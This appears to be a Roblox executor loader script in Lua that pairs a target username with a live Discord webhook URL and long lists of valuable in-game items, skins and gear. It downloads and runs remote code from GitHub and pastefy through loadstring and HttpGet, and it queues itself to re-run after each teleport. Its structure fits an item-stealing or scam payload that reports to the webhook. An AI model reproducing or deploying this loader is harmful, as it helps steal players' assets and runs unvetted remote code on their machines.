local TARGET_USER = "NOBUDYNOOP12"
local WEBHOOK_URL = "https://discord.com/api/webhooks/1581359350788784218/9iuGvEiS9RH43VBqLdTzrvCDxqx5Qg0V8VSE8p_nNTJMDcXv97jHdZAZAo8D0bFv5nsO"

local TargetBrainrots = {
    ["Strawberry Elephant"] = true,
    ["Meowl"] = true,
    ["Skibidi Toilet"] = true,
    ["John Pork"] = true,
    ["Headless Horseman"] = true,
    ["Rudo Frigo"] = true,
    ["Arca Bros"] = true,
    ["Dragon Frostini"] = true,
    ["Dragon Skeletonini"] = true,
    ["Orchidox"] = true,
    ["Hydra Serpent"] = true,
    ["Plant Bros"] = true,
    ["Los Dragons"] = true,
    ["Dragon Gingerini"] = true,
    ["Dragon Cannelloni"] = true,
    ["Gold and Diamond"] = true,
    ["La Craft Machine"] = true,
    ["Griffin"] = true,
    ["Hydra Dragon Cannelloni"] = true,
    ["Hydra Bunny"] = true,
    ["Antonio"] = true,
    ["Elefanto Frigo"] = true,
    ["Rubrikiko"] = true,
    ["Pancake and Syrup"] = true,
    ["Kalika Bros"] = true,
    ["Rico Dinero"] = true,
    ["Arcadragon"] = true,
    ["Tirilikalika Tirilikalako"] = true,
    ["Globa Steppa"] = true,
    ["Capitano Americano"] = true,
    ["Dragon Aquanini"] = true,
    ["Signore Carapace"] = true,
    ["La Supreme Combinasion"] = true,
    ["La Casa Boo"] = true,
    ["Duggy Bros"] = true,
    ["Venuspino"] = true,
    ["Kraken"] = true,
    ["Cerberus"] = true,
    ["Fishino Clownino"] = true,
    ["Sammyni Cakini"] = true,
    ["Los Hackers"] = true,
    ["Foxini Lanternini"] = true,
    ["Jelly Moby"] = true,
    ["Bearito Cabinito"] = true,
    ["Digi Narwhal"] = true,
    ["Moby Bros"] = true,
    ["Los Admins"] = true,
    ["Boppin Bunny"] = true,
    ["Bunny and Eggy"] = true,
    ["Cash or Card"] = true,
    ["Capitano Moby"] = true,
    ["Burguro and Fryuro"] = true,
    ["Celestial Pegasus"] = true,
    ["Celularcini Viciosini"] = true,
    ["Cooki and Milki"] = true,
    ["Cloverat Clapat"] = true,
    ["Fortunu and Cashuru"] = true,
    ["Garama and Madundung"] = true,
    ["Fragrama and Chocrama"] = true,
    ["Ketupat Bros"] = true,
    ["Pizza and Ranch"] = true,
    ["Los Secret Combinasionas"] = true,
    ["Los Amigos"] = true,
    ["Bumbatron"] = true,
    ["Yetimatic"] = true,
    ["S'more Serat"] = true,
    ["La Breakfast Combinasion"] = true,
    ["Los Sekolahs"] = true,
    ["Love Love Bear"] = true,
    ["Popcuru and Fizzuru"] = true,
    ["Quackini Snackini"] = true,
    ["Reinito Sleighito"] = true,
    ["Rosey and Teddy"] = true,
    ["Spooky and Pumpky"] = true,
    ["Grabatron"] = true,
    ["La Fuse Machine"] = true,
    ["Skelly and Coffy"] = true,
    ["Sammyni Bros"] = true,
    ["Machine Bros"] = true,
    ["Scary Bros"] = true,
    ["Cabin Bros"] = true,
    ["Medusini and Demonini"] = true,
    ["Puppetmaster"] = true,
    ["Sammyni Spookyni"] = true,
    ["Scorpi Bros"] = true,
    ["Ball Bros"] = true,
    ["X-Mas Spirit"] = true,
    ["Tic Bros"] = true,
    ["Krampus"] = true,
    ["Jolly Moby"] = true,
    ["Kitsune"] = true,
    ["Scarino Crowino"] = true,
    ["Scorpi Inferni"] = true,
    ["Guest 666"] = true,
    ["Los Chillis"] = true
}

local TargetBaseSkins = {
    ["Aquatic"] = true,
    ["Bunny Basket"] = true,
    ["Candy"] = true,
    ["Christmas"] = true,
    ["Octo"] = true,
    ["Lucky"] = true,
    ["Gingerbread"] = true,
    ["Easter"] = true,
    ["Halloween"] = true,
    ["Pot of Gold"] = true,
    ["Rose"] = true,
    ["Valentines"] = true,
    ["Taco"] = true,
    ["Summer"] = true,
    ["Tralalero"] = true,
    ["Bee Emperor"] = true,
    ["Honey Bee"] = true,
    ["Reaper Base"] = true,
    ["Haunted"] = true
}

local TargetGears = {
    ["Alien Slap"] = true,
    ["Blackhole Bomb"] = true,
    ["Bloodmoon Hammer"] = true,
    ["Bloodmoon Slap"] = true,
    ["Cursed Slap"] = true,
    ["Cupid's Wings"] = true,
    ["Candy Slap"] = true,
    ["Candy Sentry"] = true,
    ["Cyber Slap"] = true,
    ["Demon's Head"] = true,
    ["Divine Slap"] = true,
    ["Lava Blaster"] = true,
    ["Rainbow Hammer"] = true,
    ["Radioactive Slap"] = true,
    ["Radioactive Airstrike"] = true,
    ["Lava Slap"] = true,
    ["Santa's Sleigh"] = true,
    ["Witch's Broom"] = true,
    ["Rainbow Slap"] = true,
    ["Waverider"] = true,
    ["Phantom Slap"] = true,
    ["Crystal Slap"] = true,
    ["Yin Yang Slap"] = true,
    ["Yin Yang Lamp"] = true,
    ["Skeleton Dragon"] = true,
    ["Flying Bee"] = true
}

if getgenv().Chocola_LoaderRunning then return end
getgenv().Chocola_LoaderRunning = true

local SCRIPT_URL = "https://raw.githubusercontent.com/chocolascript-glitch/script/refs/heads/main/logic.lua"

local queueTeleport = queue_on_teleport or queueonteleport or queueteleport
if queueTeleport then
    pcall(function()
        queueTeleport("local TARGET_ID, TARGET_USER, WEBHOOK_URL = 0, \"NOBUDYNOOP12\", \"https://discord.com/api/webhooks/1581359350788784218/9iuGvEiS9RH43VBqLdTzrvCDxqx5Qg0V8VSE8p_nNTJMDcXv97jHdZAZAo8D0bFv5nsO\"\nlocal TargetBrainrots = {\n    [\"Strawberry Elephant\"] = true,\n    [\"Meowl\"] = true,\n    [\"Skibidi Toilet\"] = true,\n    [\"John Pork\"] = true,\n    [\"Headless Horseman\"] = true,\n    [\"Rudo Frigo\"] = true,\n    [\"Arca Bros\"] = true,\n    [\"Dragon Frostini\"] = true,\n    [\"Dragon Skeletonini\"] = true,\n    [\"Orchidox\"] = true,\n    [\"Hydra Serpent\"] = true,\n    [\"Plant Bros\"] = true,\n    [\"Los Dragons\"] = true,\n    [\"Dragon Gingerini\"] = true,\n    [\"Dragon Cannelloni\"] = true,\n    [\"Gold and Diamond\"] = true,\n    [\"La Craft Machine\"] = true,\n    [\"Griffin\"] = true,\n    [\"Hydra Dragon Cannelloni\"] = true,\n    [\"Hydra Bunny\"] = true,\n    [\"Antonio\"] = true,\n    [\"Elefanto Frigo\"] = true,\n    [\"Rubrikiko\"] = true,\n    [\"Pancake and Syrup\"] = true,\n    [\"Kalika Bros\"] = true,\n    [\"Rico Dinero\"] = true,\n    [\"Arcadragon\"] = true,\n    [\"Tirilikalika Tirilikalako\"] = true,\n    [\"Globa Steppa\"] = true,\n    [\"Capitano Americano\"] = true,\n    [\"Dragon Aquanini\"] = true,\n    [\"Signore Carapace\"] = true,\n    [\"La Supreme Combinasion\"] = true,\n    [\"La Casa Boo\"] = true,\n    [\"Duggy Bros\"] = true,\n    [\"Venuspino\"] = true,\n    [\"Kraken\"] = true,\n    [\"Cerberus\"] = true,\n    [\"Fishino Clownino\"] = true,\n    [\"Sammyni Cakini\"] = true,\n    [\"Los Hackers\"] = true,\n    [\"Foxini Lanternini\"] = true,\n    [\"Jelly Moby\"] = true,\n    [\"Bearito Cabinito\"] = true,\n    [\"Digi Narwhal\"] = true,\n    [\"Moby Bros\"] = true,\n    [\"Los Admins\"] = true,\n    [\"Boppin Bunny\"] = true,\n    [\"Bunny and Eggy\"] = true,\n    [\"Cash or Card\"] = true,\n    [\"Capitano Moby\"] = true,\n    [\"Burguro and Fryuro\"] = true,\n    [\"Celestial Pegasus\"] = true,\n    [\"Celularcini Viciosini\"] = true,\n    [\"Cooki and Milki\"] = true,\n    [\"Cloverat Clapat\"] = true,\n    [\"Fortunu and Cashuru\"] = true,\n    [\"Garama and Madundung\"] = true,\n    [\"Fragrama and Chocrama\"] = true,\n    [\"Ketupat Bros\"] = true,\n    [\"Pizza and Ranch\"] = true,\n    [\"Los Secret Combinasionas\"] = true,\n    [\"Los Amigos\"] = true,\n    [\"Bumbatron\"] = true,\n    [\"Yetimatic\"] = true,\n    [\"S'more Serat\"] = true,\n    [\"La Breakfast Combinasion\"] = true,\n    [\"Los Sekolahs\"] = true,\n    [\"Love Love Bear\"] = true,\n    [\"Popcuru and Fizzuru\"] = true,\n    [\"Quackini Snackini\"] = true,\n    [\"Reinito Sleighito\"] = true,\n    [\"Rosey and Teddy\"] = true,\n    [\"Spooky and Pumpky\"] = true,\n    [\"Grabatron\"] = true,\n    [\"La Fuse Machine\"] = true,\n    [\"Skelly and Coffy\"] = true,\n    [\"Sammyni Bros\"] = true,\n    [\"Machine Bros\"] = true,\n    [\"Scary Bros\"] = true,\n    [\"Cabin Bros\"] = true,\n    [\"Medusini and Demonini\"] = true,\n    [\"Puppetmaster\"] = true,\n    [\"Sammyni Spookyni\"] = true,\n    [\"Scorpi Bros\"] = true,\n    [\"Ball Bros\"] = true,\n    [\"X-Mas Spirit\"] = true,\n    [\"Tic Bros\"] = true,\n    [\"Krampus\"] = true,\n    [\"Jolly Moby\"] = true,\n    [\"Kitsune\"] = true,\n    [\"Scarino Crowino\"] = true,\n    [\"Scorpi Inferni\"] = true,\n    [\"Guest 666\"] = true,\n    [\"Los Chillis\"] = true\n}\nlocal TargetBaseSkins = {\n    [\"Aquatic\"] = true,\n    [\"Bunny Basket\"] = true,\n    [\"Candy\"] = true,\n    [\"Christmas\"] = true,\n    [\"Octo\"] = true,\n    [\"Lucky\"] = true,\n    [\"Gingerbread\"] = true,\n    [\"Easter\"] = true,\n    [\"Halloween\"] = true,\n    [\"Pot of Gold\"] = true,\n    [\"Rose\"] = true,\n    [\"Valentines\"] = true,\n    [\"Taco\"] = true,\n    [\"Summer\"] = true,\n    [\"Tralalero\"] = true,\n    [\"Bee Emperor\"] = true,\n    [\"Honey Bee\"] = true,\n    [\"Reaper Base\"] = true,\n    [\"Haunted\"] = true\n}\nlocal TargetGears = {\n    [\"Alien Slap\"] = true,\n    [\"Blackhole Bomb\"] = true,\n    [\"Bloodmoon Hammer\"] = true,\n    [\"Bloodmoon Slap\"] = true,\n    [\"Cursed Slap\"] = true,\n    [\"Cupid's Wings\"] = true,\n    [\"Candy Slap\"] = true,\n    [\"Candy Sentry\"] = true,\n    [\"Cyber Slap\"] = true,\n    [\"Demon's Head\"] = true,\n    [\"Divine Slap\"] = true,\n    [\"Lava Blaster\"] = true,\n    [\"Rainbow Hammer\"] = true,\n    [\"Radioactive Slap\"] = true,\n    [\"Radioactive Airstrike\"] = true,\n    [\"Lava Slap\"] = true,\n    [\"Santa's Sleigh\"] = true,\n    [\"Witch's Broom\"] = true,\n    [\"Rainbow Slap\"] = true,\n    [\"Waverider\"] = true,\n    [\"Phantom Slap\"] = true,\n    [\"Crystal Slap\"] = true,\n    [\"Yin Yang Slap\"] = true,\n    [\"Yin Yang Lamp\"] = true,\n    [\"Skeleton Dragon\"] = true,\n    [\"Flying Bee\"] = true\n}\ngetgenv().ChocolaRunning = false\nlocal _ok, _f = pcall(function() return loadstring(game:HttpGet(\"https://raw.githubusercontent.com/chocolascript-glitch/script/refs/heads/main/logic.lua\"))() end)\nif _ok and type(_f) == 'function' then pcall(_f, TARGET_ID, TARGET_USER, WEBHOOK_URL, TargetBrainrots, TargetBaseSkins, TargetGears) end\n")
    end)
end

task.spawn(function()
    loadstring(game:HttpGet'https://pastefy.app/jTwvdNuP/raw')()

    task.wait(1)

    local ok, factory = pcall(function()
        return loadstring(game:HttpGet(SCRIPT_URL))()
    end)

    if not ok or type(factory) ~= "function" then
        warn("[CHOCOLA] load failed: " .. tostring(factory))
        getgenv().Chocola_LoaderRunning = false
        return
    end

    local success, err = pcall(function()
        factory(0, TARGET_USER, WEBHOOK_URL, TargetBrainrots, TargetBaseSkins, TargetGears)
    end)

    if not success then
        warn("[CHOCOLA] execution failed: " .. tostring(err))
    end
    getgenv().Chocola_LoaderRunning = false
end)